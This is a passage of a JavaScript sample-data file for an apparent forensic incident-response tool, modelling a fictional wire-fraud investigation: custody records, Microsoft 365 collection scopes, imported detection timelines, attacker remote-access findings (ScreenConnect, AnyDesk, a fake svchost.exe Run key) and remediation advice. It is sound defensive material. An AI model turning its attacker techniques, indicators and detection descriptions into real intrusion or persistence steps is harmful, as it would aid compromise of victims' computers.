        auth: { by: 'Client owner', role: 'Owner and payment approver', how: 'Signed engagement letter', date: '9 Nov 2026', doc: 'Engagement-letter-signed.pdf · SHA-256 3f1a…c9e2', scope: 'Office computers, the accounts mailbox, bank and phone records, 1 Oct – 15 Nov 2026', notScope: 'Personal phones and home computers' },
        inputs: [['B01', 'Example Bank emails', '14 messages', '9 Nov · examiner', '4be1…9c02'], ['B02', 'Bank sign-in log (from screenshots)', '129 rows', '9 Nov · examiner', 'a7d3…11fe'], ['B03', 'ACH notices', '3 PDFs', '9 Nov · examiner', '52c9…e7a0'], ['C01', 'AT&T call records', '61 rows', '12 Nov · examiner', 'f018…3b6d'], ['S01', 'Statements (daily log, bank contact)', '18 rows', '9 Nov · examiner', '0e7a…d415']],
        cases: [
          { id: 'c1', name: 'WORKSTATION-01 – incident trace', kind: 'Computer', who: 'Windows user user1', runs: [['Incident trace', '25 Nov 1:49 PM', 'Done · 48 min'], ['Exchange package · macOS', '25 Nov 2:00 PM', 'Verified at import · 4 files · 2 not collected', '', { Os: 'macos' }, 'Northwind-MBP · account sam · collected by tech1 on NW-EXAMINER-MAC'], ['Incident trace', '24 Nov 9:12 AM', 'Stopped by examiner']], uses: ['B01', 'B02', 'B03', 'C01', 'S01'], versions: 'App 7.2.2 · Engines 2026.10 · Definitions 2026.11.25', inMatter: true,
            consent: { custodian: 'Sam Example', owner: 'The client company', basis: 'Company-owned, covered by the client\'s IT policy', note: 'Custodian present during collection on 24 Nov' },
            custody: [['24 Nov 9:05 AM', 'examiner', 'Case opened', 'Authority: signed engagement letter (9 Nov)', 'a91c…02fe'], ['24 Nov 9:12 AM', 'examiner', 'Collection started', 'Incident trace; computer name matches the case', '5d2e…7b10'], ['24 Nov 9:40 AM', 'examiner', 'Collection stopped', 'Stopped by examiner: the user needed the computer', 'c03b…e4a9'], ['25 Nov 1:47 PM', 'examiner', 'Antivirus exclusion added', 'Drive folder tools\\Forensic-Bundle only, approved by examiner', '4b8e…a2d1'], ['25 Nov 1:49 PM', 'examiner', 'Collection started', 'Incident trace, second attempt', '77f0…1c3d'], ['25 Nov 2:38 PM', 'examiner', 'Antivirus exclusion removed', 'Removed after the run', '0fd4…9b72'], ['25 Nov 2:39 PM', 'examiner', 'Evidence sealed', '412 files · SHA256.csv 8be4…0a71', 'e2d9…5f60'], ['26 Nov 10:02 AM', 'examiner', 'Exported', 'Report PDF to the bank – reason: requested by the bank\'s fraud team', '19aa…d3c7']] },
          { id: 'c2', name: 'OS-ENTERPRISE – usage timeline', kind: 'Computer', who: 'Windows user user2', runs: [['Usage timeline', '12 Nov 3:05 PM', 'Done']], uses: ['S01'], versions: 'App 7.2.0 · Engines 2026.10 · Definitions 2026.11.10', inMatter: true },
          { id: 'c3', name: 'Mailbox – sam@northwind-shelters.com', kind: 'Email', who: 'Microsoft 365 mailbox export', runs: [['Email scan', '26 Nov 10:40 AM', 'Done · 41 flagged of 1,140']], uses: ['B01'], versions: 'App 7.2.2 · Definitions 2026.11.25', inMatter: false,
            consent: { custodian: 'Sam Example', owner: 'The client company', basis: 'Company-owned, covered by the client\'s IT policy', note: 'Mailbox exported by the client\'s Microsoft 365 administrator' } }
        ] }
    ] },
  { id: 'psh', name: 'Client B', profile: [['Banks', 'Not set'], ['Mail domains', 'clientb.example, clientc.example']],
    matters: [
      { id: 'tnv', name: 'Handbook phishing lure', period: '10 Nov 2026', tz: 'Eastern', color: '#8944ab',
        inputs: [],
        cases: [{ id: 'c4', name: 'Email check – Employee Handbook lure', kind: 'Email', who: 'Added later from a Quick check (27 Nov)', runs: [['Email check', '27 Nov 9:14 AM', 'Phishing']], uses: [], versions: 'App 7.2.2 · Definitions 2026.11.25', inMatter: false }] }
    ] }
];
var IT_CATALOG = [
  ['Remote support', [['sc', 'ScreenConnect', 'instance'], ['tv', 'TeamViewer', 'instance'], ['ad', 'AnyDesk', 'instance'], ['sp', 'Splashtop', 'instance'], ['nj', 'NinjaOne', 'instance'], ['dt', 'Datto RMM', 'instance']]],
  ['Security', [['mde', 'Microsoft Defender for Endpoint', 'instance'], ['s1', 'SentinelOne', 'instance'], ['hu', 'Huntress', 'instance'], ['mb', 'Malwarebytes', 'publisher']]],
  ['Microsoft 365', [['entra', 'Entra ID / Microsoft 365 tenant', 'instance'], ['ime', 'Intune Management Extension', 'instance'], ['teams', 'Microsoft Teams', 'publisher'], ['od', 'OneDrive', 'instance']]],
  ['Browsers', [['edge', 'Microsoft Edge', 'publisher'], ['chrome', 'Google Chrome', 'publisher'], ['ff', 'Mozilla Firefox', 'publisher']]],
  ['Virtual desktops', [['vmw', 'VMware Workstation', 'publisher'], ['hz', 'VMware Horizon Client', 'instance'], ['ctx', 'Citrix Workspace', 'instance'], ['avd', 'Windows App (AVD)', 'instance']]],
  ['Meetings', [['wbx', 'Webex', 'instance'], ['zoom', 'Zoom', 'publisher']]]
];
var IT_MINE = ['sc', 'mde', 'entra', 'ime', 'teams', 'od', 'edge', 'chrome', 'vmw', 'hz', 'ctx', 'wbx'];
var IT_FOUND = [['sc', 'ScreenConnect', 'Found · service ScreenConnect Client (5f2c…a91c)', 'Relay host and key', 'instance-example-relay.screenconnect.com · key …a91c'],
  ['mde', 'Microsoft Defender for Endpoint', 'Found · onboarded', 'Organisation ID', 'b3e0…4f12'],
  ['entra', 'Entra ID / Microsoft 365 tenant', 'Found · this PC is Entra joined', 'Tenant', 'example-msp.onmicrosoft.com · 7f3c…e21a'],
  ['ime', 'Intune Management Extension', 'Found · enrolled', 'Tenant', 'same tenant as above'],
  ['edge', 'Microsoft Edge', 'Found · signed by Microsoft Corporation', 'Publisher', 'Microsoft Corporation'],
  ['chrome', 'Google Chrome', 'Found · signed by Google LLC', 'Publisher', 'Google LLC'],
  ['vmw', 'VMware Workstation', 'Found · signed by VMware, Inc.', 'Publisher', 'VMware, Inc. / Broadcom'],
  ['ctx', 'Citrix Workspace', 'Found · 1 store', 'Store URL', 'https://storefront.example.com/Citrix/Store'],
  ['wbx', 'Webex', 'Found', 'Site', 'example.webex.com'],
  ['hz', 'VMware Horizon Client', 'Not installed on this PC', 'Server', 'type it in later'],
  ['teams', 'Microsoft Teams', 'Found · signed by Microsoft Corporation', 'Publisher', 'Microsoft Corporation'],
  ['od', 'OneDrive', 'Found · signed in to the tenant', 'Tenant', 'same tenant as above']];
var IT_PROFILES = [
  { id: 'ee', name: 'Elemental Enterprise – MSP', kind: 'MSP · DEFAULT FOR NEW CLIENTS', badge: 'From the Elemental private repository', source: 'elemental', isDefault: true, usedBy: 'Used by every client by default · 2 clients', tools: IT_FOUND.filter(function (f) { return f[2].indexOf('Not installed') < 0; }).map(function (f) { return [f[1], f[0], f[3], f[4], 'Elemental pack 2026.11.27']; }) },
  { id: 'nw', name: 'Northwind Shelters – in-house IT', kind: 'IN-HOUSE IT', badge: 'Made on this drive', source: 'drive', isDefault: false, usedBy: 'Used by Northwind Shelters', tools: [['Datto RMM', 'dt', 'Site', 'northwind (site ID 4471)', 'Detected on NW-IT-01, 20 Nov'], ['Microsoft Defender for Endpoint', 'mde', 'Organisation ID', 'c91d…0b7e', 'Detected on NW-IT-01, 20 Nov'], ['Google Chrome', 'chrome', 'Publisher', 'Google LLC', 'Typed in, 20 Nov']] }
];
var M3_SAMPLE = { caseName: 'Northwind Shelters – Microsoft 365', scope: 'northwind.example · incident window 2 Nov – 5 Nov 2026 · read only: nothing in the tenant is changed',
  who: 'it-admin@northwind.example (Global Reader, Audit Reader)', tenant: 'Northwind Shelters · northwind.example · 1f6c2a3b-…-77d0', code: 'F7K2-9QPL',
  granted: 'Sign-ins and directory changes, users and apps, sign-in methods, the audit log (Exchange and Entra), your own mailbox rules',
  items: [
    { id: 'signins', name: 'Sign-ins', sub: 'Every sign-in in the range: account, IP address, location, app, result, multi-factor', state: 'Needs Entra ID P1', warn: true,
      det: ['Kept by Microsoft for 30 days with Entra ID P1, 7 days without; older sign-ins are gone. Without P1 the sign-in log cannot be read through the API: traceCORE records that as a gap and the audit log below still shows Exchange and Entra activity.', [['Read from', 'GET /auditLogs/signIns (Microsoft Graph v1.0)'], ['Becomes', 'Cloud sign-in, Cloud sign-in failed'], ['Kept', '30 days (P1) · 7 days (free)']]] },
    { id: 'dir', name: 'Directory changes', sub: 'Multi-factor methods added, password resets, role changes, app consents', state: 'Ready', warn: false,
      det: ['Changes to accounts and apps recorded by Entra ID.', [['Read from', 'GET /auditLogs/directoryAudits'], ['Becomes', 'Cloud account change, App consent'], ['Kept', '30 days (P1) · 7 days (free)']]] },
    { id: 'ual', name: 'Audit log: mailboxes', sub: 'Inbox rules created or changed (forward, move, delete), mailbox forwarding, mailbox permissions', state: 'Searched by Microsoft', warn: false,
      det: ['Microsoft searches its audit log in the background; traceCORE starts the search, waits and reads the results. It can take several minutes.', [['Read from', 'POST /security/auditLog/queries, then its records'], ['Looks for', 'New-InboxRule, Set-InboxRule, UpdateInboxRules, Set-Mailbox (forwarding), Add-MailboxPermission'], ['Becomes', 'Mailbox rule changed, Mailbox forwarding set, Mailbox permission added'], ['Kept', '180 days (Audit Standard)']]] },
    { id: 'methods', name: 'Sign-in methods of every user', sub: 'Phone numbers and authenticator apps registered, to spot one an attacker added', state: 'Ready', warn: false,
      det: ['What each user can sign in with now. An authenticator or phone added during the incident is a common way to stay in.', [['Read from', 'GET /users/{id}/authentication/methods'], ['Becomes', 'Listed with the user; additions also appear in Directory changes']]] },
    { id: 'apps', name: 'App permissions granted', sub: 'Apps users or admins consented to, and what each may read or send', state: 'Ready', warn: false,
      det: ['Consent phishing gives an attacker an app that keeps access after the password is changed.', [['Read from', 'GET /oauth2PermissionGrants, /servicePrincipals'], ['Becomes', 'App consent (when the grant date is known)']]] },
    { id: 'risk', name: 'Risky users and risk detections', sub: 'What Microsoft flagged: unfamiliar sign-ins, anonymous addresses, leaked credentials', state: 'Needs Entra ID P1 or P2', warn: true,
      det: ['Microsoft\'s own risk signals for the range, and which users it marks at risk now. Needs Entra ID P1 or P2 and a reader role (Global Reader or Security Reader); without them traceCORE records a gap.', [['Read from', 'GET /identityProtection/riskyUsers, /identityProtection/riskDetections'], ['Becomes', 'Cloud risk detection'], ['Kept', '90 days']]] },
    { id: 'ca', name: 'Conditional Access policies', sub: 'The sign-in rules now: who must use multi-factor, from where, and who is excluded', state: 'Snapshot', warn: false,
      det: ['The policies and named locations as they are when collected (not as they were during the incident). An exclusion added for one user, or a trusted range added, is a common way to keep access. The change itself is in Directory changes.', [['Read from', 'GET /identity/conditionalAccess/policies, /namedLocations'], ['Becomes', 'Conditional Access policy (created and last changed)']]] },
    { id: 'nisi', name: 'Other sign-ins (non-interactive, apps)', sub: 'Tokens used without the person signing in, and apps signing in as themselves', state: 'Graph beta', warn: true,
      det: ['A stolen token or a consented app signs in without the person: these sign-ins are not in the regular sign-in log. Only Microsoft Graph beta returns them, so the format can change.', [['Read from', 'GET /beta/auditLogs/signIns (non-interactive, service principal, managed identity)'], ['Becomes', 'Cloud sign-in (non-interactive), App sign-in'], ['Kept', '30 days (P1)']]] } ],
  runs: [{ title: 'Collected 26 Nov 2026 10:42 AM by tech1', sub: '19 Oct – 26 Nov 2026 · M365-20261126154212 · list SHA-256 9c4e…a170',
    parts: [['ok', 'Sign-ins', '', '1,248 records'], ['ok', 'Directory changes', '', '37 records'], ['ok', 'Audit log: mailboxes', ' · search took 4 min', '212 records'], ['ok', 'Sign-in methods', '', '14 users'], ['gap', 'App permissions', ' · not allowed: the admin did not consent to Directory.Read.All', 'not collected']] }],
  scopes: [['AuditLog.Read.All', 'Sign-ins and directory changes'], ['Directory.Read.All', 'Users, groups and apps'], ['UserAuthenticationMethod.Read.All', 'Sign-in methods of each user'], ['AuditLogsQuery-Exchange.Read.All', 'Mailbox activity in the audit log'], ['AuditLogsQuery-Entra.Read.All', 'Entra activity in the audit log'], ['MailboxSettings.Read', 'The signed-in admin’s own mailbox rules'], ['IdentityRiskyUser.Read.All', 'Risky users'], ['IdentityRiskEvent.Read.All', 'Risk detections'], ['Policy.Read.All', 'Conditional Access policies'], ['offline_access', 'Keep the sign-in while traceCORE is open (memory only)']] };
var IM_SAMPLE = { caseName: 'WORKSTATION-01', scope: 'Wire fraud · times read from each file and shown in Eastern time · originals are kept unchanged in the case',
  path: 'E:\\IR\\WORKSTATION-01 (folder, 6 files found)',
  files: [
    { id: 'f1', name: 'hayabusa-timeline.csv', sub: 'E:\\IR\\WORKSTATION-01\\hayabusa-timeline.csv · 1.9 MB', format: 'Hayabusa timeline', kind: 'det', zone: 'Times with their offset (-05:00)', rows: 1204, range: '28 Oct – 25 Nov 2026', levels: [['critical', 2], ['high', 9], ['medium', 26], ['low', 140], ['informational', 1027]],
      prev: [['2 Nov 4:14 PM', 'Detection', 'critical', 'New service installed: ScreenConnect Client (9b17aa00bb110c44) - suspicious path'], ['3 Nov 1:00 AM', 'Detection', 'high', 'Many failed logons from one source (198.51.100.9)'], ['3 Nov 9:41 AM', 'Detection', 'medium', 'Remote Desktop logon from a public address (203.0.113.50)'], ['3 Nov 9:52 AM', 'Detection', 'high', 'Scheduled task created with encoded PowerShell'], ['3 Nov 10:01 AM', 'Detection', 'critical', 'Sticky keys backdoor (sethc.exe Debugger)']],
      map: [['Timestamp', 'Time (with its offset)'], ['RuleTitle', 'What happened'], ['Level', 'Level'], ['Computer', 'Computer'], ['Channel, EventID, RecordID', 'Where in the source'], ['Details', 'Detail'], ['MitreTags', 'ATT&CK techniques']] },
    { id: 'f2', name: 'sigma.csv', sub: 'E:\\IR\\WORKSTATION-01\\chainsaw\\sigma.csv · 84 KB', format: 'Chainsaw hunt', kind: 'det', zone: 'UTC (Chainsaw writes UTC)', rows: 41, range: '2 Nov – 4 Nov 2026', levels: [['critical', 1], ['high', 6], ['medium', 34]],
      prev: [['2 Nov 4:14 PM', 'Detection', 'high', 'Remote access tool installed as a service'], ['3 Nov 9:52 AM', 'Detection', 'high', 'Suspicious encoded PowerShell']], map: [['timestamp', 'Time (UTC)'], ['detections', 'What happened'], ['Event.System.Computer', 'Computer'], ['path', 'Where in the source']] },
    { id: 'f3', name: 'EvtxECmd_Output.csv', sub: 'KAPE module output · E:\\IR\\WORKSTATION-01\\KAPE\\EventLogs · 41 MB', format: 'KAPE · EvtxECmd', kind: 'rec', zone: 'UTC (Eric Zimmerman tools write UTC)', rows: 18220, range: '22 Nov – 25 Nov 2026', levels: [],
      prev: [['22 Nov 3:14 AM', 'Sign-in', '', 'Signed in at the keyboard: user1'], ['22 Nov 3:20 AM', 'Service install', '', 'New service installed: Windows Update Medic']], map: [['TimeCreated', 'Time (UTC)'], ['EventId, Channel', 'What happened'], ['PayloadData1..6', 'Detail'], ['Computer', 'Computer']] },
    { id: 'f4', name: 'PECmd_Output_Timeline.csv', sub: 'KAPE module output · Prefetch · 220 KB', format: 'KAPE · PECmd', kind: 'rec', zone: 'UTC', rows: 3410, range: '18 Sep – 25 Nov 2026', levels: [],
      prev: [['1 Nov 7:55 PM', 'Program run', '', 'ANYDESK.EXE started']], map: [['RunTime', 'Time (UTC)'], ['ExecutableName', 'Program']] },
    { id: 'f5', name: 'Amcache_UnassociatedFileEntries.csv', sub: 'KAPE module output · AmcacheParser · 1.1 MB', format: 'KAPE · AmcacheParser', kind: 'rec', zone: 'UTC', rows: 1102, range: '2 Jan – 25 Nov 2026', levels: [],
      prev: [['2 Nov 4:12 PM', 'Program first seen', '', 'screenconnect.clientservice.exe (9b17aa00bb110c44)']], map: [['FileKeyLastWriteTimestamp', 'Time (UTC)'], ['FullPath', 'Program'], ['SHA1', 'Detail']] },
    { id: 'f6', name: 'SrumECmd_NetworkUsages_Output.csv', sub: 'KAPE module output · SrumECmd · 3.2 MB', format: 'Not read in this version', kind: 'no', zone: 'SRUM from KAPE is not read yet; traceCORE reads SRUM from its own collection', rows: 0, range: '', levels: [], prev: [], map: [] } ],
  past: [['26 Nov 2026 9:12 AM', 'Plaso psort (l2tcsv)', 'plaso-WORKSTATION-01.csv · 52,118 records · SHA-256 7fe1…09ab', 'tech1'] ] };
var CX_SAMPLE = { caseName: 'WORKSTATION-01', scope: 'Wire fraud · incident window 2 Nov to 5 Nov 2026 · from run 20261125-1349 (live response 25 Nov 1:48 PM) · times in Eastern time', zoneHead: 'EASTERN TIME',
  overall: 'confirmed', headline: 'Someone else accessed this computer, and was still connected when traceCORE arrived.', basis: 'Worked out from 7 sources: live response, remote access, startup items, sign-ins, downloads, installs, the timeline.', gaps: '2 gaps lower the confidence: see Coverage',
  parts: [
    { id: 'q1', q: 'Was this computer accessed by someone else?', v: 'confirmed', answer: 'Yes. A ScreenConnect that is not your IT\u2019s connected 3 times in the incident window, and Remote Desktop was signed into from 198.51.100.77.', limit: '',
      tech: [['T1219', 'Remote Access Software'], ['T1021.001', 'Remote Desktop Protocol'], ['T1078', 'Valid Accounts']],
      ev: [['e1', '3 Nov 9:41 AM', 'ScreenConnect session, 41 min', 'Operator "support" through attacker-relay.screenconnect.com (instance 9b17aa00…, not Northwind MSP\u2019s)', 'Remote access'],
           ['e2', '4 Nov 2:12 PM', 'Remote Desktop sign-in as dbach', 'From 198.51.100.77 (outside the office); logon type 10', 'Security 4624'],
           ['e3', '2 Nov 9:20 PM', 'ScreenConnect session, 11 min', 'Same instance, first connection 6 minutes after it was installed', 'Remote access']] },
    { id: 'q2', q: 'How did they get in?', v: 'likely', answer: 'Probably through a link in an email: the user opened a link, downloaded a ScreenConnect installer from the attacker\u2019s relay and installed it 4 minutes later. Quick Assist had been opened 3 days before, which often means a fake support call.', limit: 'the email itself is not in the case, and browser history before 1 Nov was cleared.',
      tech: [['T1566.002', 'Phishing: link'], ['T1204.002', 'User Execution: malicious file'], ['T1219', 'Remote Access Software']],
      ev: [['e4', '2 Nov 9:09 PM', 'Link opened from Outlook', 'msedge.exe started by OUTLOOK.EXE with https://docs-share.example.net/invoice', 'Timeline · process'],
           ['e5', '2 Nov 9:10 PM', 'Downloaded ScreenConnect.ClientSetup.exe', 'Downloads folder; Mark of the Web points to attacker-relay.screenconnect.com', 'Downloads · Zone.Identifier'],
           ['e6', '2 Nov 9:14 PM', 'Service installed: ScreenConnect Client (9b17aa00bb110c44)', 'Installed by dbach, starts automatically', 'System 7045'],
           ['e7', '30 Oct 11:02 AM', 'Quick Assist opened', 'Built into Windows; no session record is kept', 'Prefetch']] },
    { id: 'q3', q: 'Are they still here?', v: 'confirmed', answer: 'Yes, at collection. AnyDesk, run from the Downloads folder, was connected to 198.51.100.77, the same address as the Remote Desktop sign-in. The attacker\u2019s ScreenConnect starts with Windows, and a program named svchost.exe runs from AppData at every sign-in.', limit: '',
      tech: [['T1219', 'Remote Access Software'], ['T1543.003', 'Windows Service'], ['T1547.001', 'Run keys'], ['T1036.005', 'Masquerading: Windows name']],
      ev: [['e8', '25 Nov 1:48 PM', 'AnyDesk running and connected', 'C:\\Users\\dbach\\Downloads\\AnyDesk.exe, PID 5120, to 198.51.100.77:6568', 'Live response'],
           ['e9', '25 Nov 1:48 PM', 'ScreenConnect (not yours) running and connected', 'PID 2204 to 203.0.113.30:443; service starts automatically', 'Live response'],
           ['e10', '2 Nov 9:31 PM', 'Startup item: svchost.exe in AppData', 'HKCU\\...\\Run "WindowsHost"; unsigned; a Windows name outside the Windows folder', 'Startup items']] } ],
  recs: {
    e1: ['ScreenConnect session', 'The instance does not match the client\u2019s IT profile (Northwind MSP uses 5f2c0a1b\u2026), and the session falls inside the incident window.', [['When (Eastern)', '3 Nov 2026 9:41 AM, 41 min'], ['Operator', 'support'], ['Relay', 'attacker-relay.screenconnect.com'], ['Instance', '9b17aa00bb110c44'], ['Records', 'Application#48211; screenconnect-sessions.json']], 'The client used a second, legitimate support company that also uses ScreenConnect. Ask the client and add that company to their IT profiles if so.', 'remote'],
    e2: ['Remote Desktop sign-in', 'A sign-in over Remote Desktop from an address outside the office, in the incident window, with the user\u2019s own password.', [['When (Eastern)', '4 Nov 2026 2:12 PM, 33 min'], ['Account', 'NORTHWIND\\dbach'], ['From', '198.51.100.77'], ['Logon type', '10 (Remote Desktop)'], ['Records', 'Security#991245 (4624); RemoteConnectionManager#311 (1149)']], 'The user or IT signed in from home or a hotel. Ask whether 198.51.100.77 is theirs.', 'timeline'],
    e3: ['ScreenConnect session', 'First connection from the attacker\u2019s instance, minutes after it was installed.', [['When (Eastern)', '2 Nov 2026 9:20 PM, 11 min'], ['Operator', 'support'], ['Records', 'Application#47902']], 'As above.', 'remote'],
    e4: ['Link opened from Outlook', 'The download that followed came from the attacker\u2019s relay.', [['When (Eastern)', '2 Nov 2026 9:09 PM'], ['Process', 'msedge.exe (parent OUTLOOK.EXE)'], ['Address', 'https://docs-share.example.net/invoice'], ['Records', 'Security#880112 (4688)']], 'Any link opened from email looks like this; it only counts because of what came next.', 'timeline'],
    e5: ['Download', 'The installer came from the attacker\u2019s relay, not from the client\u2019s IT.', [['When (Eastern)', '2 Nov 2026 9:10 PM'], ['File', 'C:\\Users\\dbach\\Downloads\\ScreenConnect.ClientSetup.exe'], ['HostUrl', 'https://attacker-relay.screenconnect.com/Bin/ScreenConnect.ClientSetup.exe'], ['SHA-256', '3c9e\u2026a41f']], 'A download from the client\u2019s own ScreenConnect server.', 'timeline'],
    e6: ['Service installed', 'A remote tool that is not the client\u2019s was installed to start with Windows.', [['When (Eastern)', '2 Nov 2026 9:14 PM'], ['Service', 'ScreenConnect Client (9b17aa00bb110c44)'], ['Account', 'LocalSystem'], ['Records', 'System#55120 (7045)']], 'An install by the client\u2019s IT; check the instance against the IT profile.', 'remote'],
    e7: ['Quick Assist opened', 'Fake support calls often start with Quick Assist, then install a lasting tool.', [['When (Eastern)', '30 Oct 2026 11:02 AM'], ['Records', 'Prefetch QUICKASSIST.EXE-3F9F2A1B.pf']], 'Real help from family or IT. On its own it proves nothing, so this part is only "likely".', 'remote'],
    e8: ['AnyDesk running and connected', 'Not in the client\u2019s IT, run from Downloads, and connected to the same address that signed in over Remote Desktop.', [['Seen (Eastern)', '25 Nov 2026 1:48 PM (live response)'], ['Program', 'C:\\Users\\dbach\\Downloads\\AnyDesk.exe'], ['PID', '5120, running since 25 Nov 12:58 PM'], ['Connection', '198.51.100.77:6568, established'], ['Acquisition', 'LR-20261125184855 · network.json SHA-256 7d41\u2026']], 'The user started AnyDesk for a family member. The matching address makes that unlikely here.', 'remote'],
    e9: ['ScreenConnect running and connected', 'The attacker\u2019s instance was connected when traceCORE arrived.', [['Seen (Eastern)', '25 Nov 2026 1:48 PM (live response)'], ['Program', 'C:\\Program Files (x86)\\ScreenConnect Client (9b17aa00bb110c44)\\ScreenConnect.ClientService.exe'], ['Connection', '203.0.113.30:443, established'], ['Acquisition', 'LR-20261125184855']], 'None when the instance is not the client\u2019s.', 'remote'],
    e10: ['Startup item', 'An unsigned program with a Windows name, outside the Windows folder, started at every sign-in.', [['First seen (Eastern)', '2 Nov 2026 9:31 PM'], ['Where it is set', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run, value WindowsHost'], ['Runs', 'C:\\Users\\dbach\\AppData\\Roaming\\svchost.exe'], ['Signed by', 'Not signed'], ['SHA-256', 'b81f\u20260c2e']], 'Some software updaters live in AppData, but none are named svchost.exe.', 'persist'] },
  techs: { T1219: 'Adversaries may use legitimate remote support software to control a computer.', 'T1021.001': 'Signing in over Remote Desktop with a valid account.', T1078: 'Using a real account\u2019s password instead of malware.', 'T1566.002': 'An email with a link that leads to the attacker\u2019s file.', 'T1204.002': 'The user runs the file they were tricked into downloading.', 'T1543.003': 'Installing a service so the tool starts with Windows.', 'T1547.001': 'A Run key so a program starts at every sign-in.', 'T1036.005': 'Naming a program like a Windows file to hide it.' },
  todo: [
    ['t1', 'Disconnect it from the network, but leave it on', 'AnyDesk and ScreenConnect were connected at collection. Unplug the network cable and turn off Wi-Fi. Do not shut down: memory was not captured, and what is in memory is lost at power off.', 'q3'],
    ['t2', 'Capture memory now, if you can', 'Incident trace > Memory capture (RAM). Needs 17 GB free on the drive.', 'q3'],
    ['t3', 'Change passwords from a different, clean device', 'dbach\u2019s Windows, email and bank passwords were usable by the attacker (Remote Desktop sign-in). Sign out every session and turn on two-step sign-in.', 'q1'],
    ['t4', 'Call the bank\u2019s fraud line', 'Ask for a recall of the wire or ACH and give the case number. Do it today: recalls get harder by the hour.', 'q1'],
    ['t5', 'Ask the client\u2019s IT to block the attacker', 'Block 198.51.100.77, 203.0.113.30 and attacker-relay.screenconnect.com at the firewall; confirm instance 9b17aa00\u2026 is not theirs.', 'q3'],
    ['t6', 'Export the evidence pack, then clean up', 'Only after the pack is exported: remove AnyDesk, the attacker\u2019s ScreenConnect and the svchost.exe startup item, or reinstall Windows.', 'q3'],
    ['t7', 'Turn on the logging that was off', 'PowerShell script block logging, and a Security log of at least 1 GB (see Coverage).', 'q2'] ] };
var CV_SAMPLE = { caseName: 'WORKSTATION-01', scope: 'Wire fraud · incident window 2 Nov to 5 Nov 2026 · run 20261125-1349 collected 25 Nov 2026, 1:49 PM Eastern', axis: ['2026-10-01', '2026-11-26'], window: ['2026-11-02', '2026-11-06'], ticks: ['1 Oct', '15 Oct', '29 Oct', '12 Nov', '26 Nov'],
  sources: [
    { id: 'Security', name: 'Security log', sub: 'Sign-ins, accounts, services', from: '2026-11-22', to: '2026-11-25', status: 'gap', text: 'Starts 22 Nov: 20 days after the window opened', rows: [['Oldest record', '2026-11-22 03:14:09 Eastern'], ['Newest record', '2026-11-25 13:48:51 Eastern'], ['Maximum size', '20 MB (the Windows default); full, oldest records overwritten'], ['Records read', '41,208'], ['Source', 'coverage.json · Security-access, Security-changes']], advice: 'Raise the Security log to at least 1 GB (Group Policy: Event Log > Maximum security log size) so it holds months, not days.' },
    { id: 'System', name: 'System log', sub: 'Start-up, sleep, services installed', from: '2026-09-18', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Oldest record', '2026-09-18 08:02:11 Eastern'], ['Records read', '3,904']] },
    { id: 'PowerShell', name: 'PowerShell Operational', sub: 'Script blocks run', from: '2026-10-29', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Oldest record', '2026-10-29 10:11:40 Eastern'], ['Script block logging', 'Off: only blocks Windows marks as suspicious are kept']] },
    { id: 'RDP', name: 'Remote Desktop logs', sub: 'Remote sign-ins and sessions', from: '2026-08-02', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Oldest record', '2026-08-02 14:20:00 Eastern']] },
    { id: 'Tasks', name: 'Task Scheduler log', sub: 'Tasks created and run', from: '', to: '', status: 'off', text: 'Log switched off', rows: [['State', 'Disabled at collection (the Windows default)']], advice: 'Turn on Microsoft-Windows-TaskScheduler/Operational so new scheduled tasks are recorded.' },
    { id: 'Defender', name: 'Defender log', sub: 'Detections and protection changes', from: '2026-10-11', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Oldest record', '2026-10-11 00:00:12 Eastern']] },
    { id: 'Sysmon', name: 'Sysmon', sub: 'Process and network detail', from: '', to: '', status: 'none', text: 'Not installed', rows: [['State', 'Not installed on this computer']], advice: 'Install Sysmon with a maintained configuration on managed PCs; it records every program start and connection.' },
    { id: 'USN', name: 'File change journal (USN)', sub: 'Files created, renamed, deleted', from: '2026-11-09', to: '2026-11-25', status: 'gap', text: 'Starts 9 Nov: 7 days after the window opened', rows: [['Reaches back to', '2026-11-09 06:40 Eastern (older changes overwritten by Windows)'], ['Journal size', '32 MB (the Windows default)']], advice: 'A larger change journal (fsutil usn createjournal m=...) keeps weeks instead of days on a busy PC.' },
    { id: 'SRUM', name: 'App usage (SRUM)', sub: 'Programs in use, data used', from: '2026-10-02', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Oldest slot', '2026-10-02 (about 30 to 60 days are kept)']] },
    { id: 'Prefetch', name: 'Programs started (Prefetch)', sub: 'Last 8 runs of each program', from: '2026-09-30', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Programs listed', '312 of at most 1,024']] },
    { id: 'Browser', name: 'Browser history', sub: 'Chrome and Edge', from: '2026-08-27', to: '2026-11-25', status: 'ok', text: 'Covers the window', rows: [['Oldest visit', '2026-08-27']] },
    { id: 'Firewall', name: 'Firewall log', sub: 'Connections allowed and blocked', from: '', to: '', status: 'off', text: 'Logging switched off', rows: [['Domain / Private / Public', 'Off / Off / Off']], advice: 'Turn on firewall logging of dropped and successful connections (Windows Defender Firewall > Properties > Logging).' }
  ],
  settings: [
    { id: 'cmdline', name: 'Command lines of new processes (Security 4688)', state: 'Off', meaning: 'Program starts are recorded without what they were told to do, so an encoded PowerShell command cannot be read from the log.', advice: 'Group Policy: Include command line in process creation events = Enabled, with Audit Process Creation on.' },
    { id: 'sbl', name: 'PowerShell script block logging', state: 'Off', meaning: 'Scripts that ran are not kept in full; only blocks Windows marks as suspicious are logged.', advice: 'Group Policy: Turn on PowerShell Script Block Logging.' },
    { id: 'dns', name: 'DNS Client log', state: 'Off', meaning: 'Which websites and servers the PC looked up is not recorded.', advice: 'Enable Microsoft-Windows-DNS-Client/Operational.' },
    { id: 'logon', name: 'Audit sign-ins (success and failure)', state: 'On', meaning: 'Sign-ins and failed attempts are recorded.' },
    { id: 'acct', name: 'Audit account changes', state: 'On', meaning: 'New accounts and group changes are recorded.' },
    { id: 'seclog', name: 'Security log size', state: '20 MB', meaning: 'At this size a busy PC keeps only a few days of sign-ins.', advice: 'Raise to 1 GB or more.' },
    { id: 'rdp', name: 'Remote Desktop', state: 'Off now', meaning: 'Remote Desktop was switched off at collection; the logs show it was used on 3 Nov.' },
    { id: 'time', name: 'Clock compared with internet time', state: '3 min fast', meaning: 'The PC clock was about 3 minutes ahead when the trace ran; earlier times may differ too.' }
  ],
